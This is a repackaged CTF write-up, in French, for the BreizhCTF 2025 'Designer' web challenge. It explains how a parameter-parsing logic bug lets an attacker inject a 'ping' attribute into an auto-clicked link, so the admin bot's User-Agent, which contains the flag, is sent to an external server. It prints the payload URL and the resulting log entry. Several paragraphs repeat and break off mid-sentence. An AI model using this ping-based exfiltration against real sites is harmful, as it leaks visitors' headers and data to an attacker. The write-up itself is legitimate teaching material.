# Designer

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CB768073F0D9E77D`
> Repository: BreizhCTF/breizhctf-2025
> Original path: web/designer/solve/WRITEUP.md
> Source: https://github.com/BreizhCTF/breizhctf-2025/blob/a01a4f3b2a3c6df7f89a9176078272046fc1e118/web/designer/solve/WRITEUP.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Breizhctf 2025
**Difficulty:** 

## Description

Le challenge est une UI permettant de générer des boutons avec un lien cliquable sans *trop* faire d'HTML/CSS. Le code source est mis à disposition. En regardant les sources, on constate que le flag du challenge est contenu dans l'User-Agent du bot qui joue ici le rôle d'admin. Il peut être atteint au travers d'un système de reporting de vulnérabilites. designer/bot/bot.js designer/app/app.py Notre objectif est donc de faire fuiter l'User-Agent de l'administrateur en réussissant à le rediriger sur un endpoint que l'on contrôle, cependant il n'est à priori pas possible de lui envoyer un lien autre que la plateforme de génération de boutons.

## Concept

Le challenge est une UI permettant de générer des boutons avec un lien cliquable sans *trop* faire d'HTML/CSS. Le code source est mis à disposition. En regardant les sources, on constate que le flag du challenge est contenu dans l'User-Agent du bot qui joue ici le rôle d'admin. Il peut être atteint au travers d'un système de reporting de vulnérabilites. designer/bot/bot.js designer/app/app.py Notre objectif est donc de faire fuiter l'User-Agent de l'administrateur en réussissant à le rediriger sur un endpoint que l'on contrôle, cependant il n'est à priori pas possible de lui envoyer un lien autre que la plateforme de génération de boutons.

## Objective

Reproduce the documented solution for Designer and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Découverte du challenge
- Découverte du challenge (command 2)
- Logic Bug
- Flag

## Phases

### analysis: Découverte du challenge

Le challenge est une UI permettant de générer des boutons avec un lien cliquable sans *trop* faire d'HTML/CSS. Le code source est mis à disposition. En regardant les sources, on constate que le flag du challenge est contenu dans l'User-Agent du bot qui joue ici le rôle d'admin. Il peut être atteint au travers d'un système de reporting de vulnérabilites. designer/bot/bot.js designer/app/app.py Notre objectif est donc de faire fuiter l'User-Agent de l'administrateur en réussissant à le rediriger s

```js
if (process.env.FLAG) {
            await page.setUserAgent(process.env.FLAG);
        }
```

### analysis: Découverte du challenge (command 2)

Le challenge est une UI permettant de générer des boutons avec un lien cliquable sans *trop* faire d'HTML/CSS. Le code source est mis à disposition. En regardant les sources, on constate que le flag du challenge est contenu dans l'User-Agent du bot qui joue ici le rôle d'admin. Il peut être atteint au travers d'un système de reporting de vulnérabilites. designer/bot/bot.js designer/app/app.py Notre objectif est donc de faire fuiter l'User-Agent de l'administrateur en réussissant à le rediriger s

```py
@app.route('/report', methods=['POST', 'GET'])
def report():
    if request.method == 'POST':
        if 'url' in request.form:
            url = request.form['url']
            if url == '':
                return render_template('report.html', error='Merci de renseigner une URL à signaler.')
            if not match(environ.get('URL_REGEX', r'https?:\/\/localhost:5000/'), url):
                return render_template('report.html', error=f'Vous ne pouvez uniquement entrer des URL à signaler commençant par : {environ.get("URL_REGEX", r"https?://localhost:5000/")}')
            else:
                try:
                    post(f'{environ.get('ADMIN_ENDPOINT', 'http://bot:8000/report')}', json={'url': url})
                except Exception as e:
                    return render_template('report.html', error=f"Impossible de signaler aux administrateurs. {e}")
                return render_template('report.html', success="Signalement effecttué, merci d'attendre que les administrateurs consultent votre signalement.")
        else:
            return render_template('report.html', error='Merci de renseigner une URL à signaler.')
    else:
        return render_template('report.html')
```

### analysis: Logic Bug

La fonctionnalité de génération du bouton permet d'ajouter des attributs personnalisés pour le bouton mais pas pour le lien. Il est possible de contourner cela dû à un bug de logique dans la fonction de génération du bouton : designer/app/app.py Une boucle for parsant toute la configuration du bouton passée au travers de paramètres GET commence par ignorer le paramètre autoclick pour plus tard. Ensuite si le paramètre commence par CUSTOMATTR- on considère que celui-ci doit aller dans les attribu

```py
button_attributes = {
        "autofocus": 0,
        "disabled": 0,
        "commandfor": 0,
        "command": 0,
        "type": 0,
        "name": 0,
        "form": 0,
        "style": 0,
    }
    link_attributes = {
        "href": "http://localhost.local/",
        "rel": 0,
        "target": 0,
        "hreflang": 0,
    }

    if len(request.args) > 0:
        try:
            if 'autoclick' in request.args:
                autoclick = True

            for key, value in request.args.items():
                if key == 'autoclick':
                    continue
                elif key.startswith('CUSTOMATTR-'):
                    button_attributes[key.split('-')[1]] = value
                elif key in button_attributes:
                    if value=='none' and key in button_attributes:
                        button_attributes.pop(key)
                    else:
                        button_attributes[key] = value
                else:
                    if value=='none' and key in link_attributes:
                        link_attributes.pop(key)
                    else:
                        link_attributes[key] = value
        except Exception as e:
            return render_template('designer.html', error=e)
```

### flag_recovery: Flag

En chaînant les éléments précédemment trouvés, il est possible de construire la charge de génération suivante (en retirant le CUSTOMATTR- du lien): http://designer:8000/designer?command=none&type=button&name=&form=&style=&ping=http%3A%2F%2Fbwlryq.net%2Fping&hreflang=none&rel=none&target=_self&autoclick=on En passant cette charge à l'administrateur, celui-ci cliquera automatiquement sur le lien et l'attribut ping permettra de récupérer son User-Agent qui contient le flag.

**Expected:** ╭─root@rp /var/log/caddy
╰─➤  cat bwlryq.net.log | grep "ping"
{"level":"info","ts":1739738174.586391,"logger":"http.log.access.log2","msg":"handled request","request":{"remote_ip":"{target_ip}","remote_port":"62158","client_ip":"{target_ip}","proto":"HTTP/2.0","method":"GET","host":"blog.bwlryq.net","uri":"/ping","headers":{"Accept-Encoding":["gzip, deflate, br, zstd"],"Cache-Control":["max-age=0"],"Sec-Fetch-Dest":["empty"],"User-Agent":["<REDACTED_FLAG>"],"Ping-To":["http://localhost.local/"],"Sec-Fetch-Site":["cross-site"],"Priority":["u=4, i"],"Sec-Fetch-Mode":["no-cors"],"Ping-From":["http://designer:8000/designer?command=none&type=button&name=&form=&style=&ping=http%3A%2F%2Fbwlryq.net%2Fping&hreflang=none&rel=none&target=_self&autoclick=on"],"Accept":["*/*"],"Accept-Language":["en-US,en;q=0.9"]},"tls":{"resumed":false,"version":772,"cipher_suite":4867,"proto":"h2","server_name":"blog.bwlryq.net"}},"bytes_read":0,"user_id":"","duration":0.002355725,"siz

## Source

- Repository: `BreizhCTF/breizhctf-2025`
- Path: `web/designer/solve/WRITEUP.md`
- Commit: `a01a4f3b2a3c6df7f89a9176078272046fc1e118`
- URL: https://github.com/BreizhCTF/breizhctf-2025/blob/a01a4f3b2a3c6df7f89a9176078272046fc1e118/web/designer/solve/WRITEUP.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
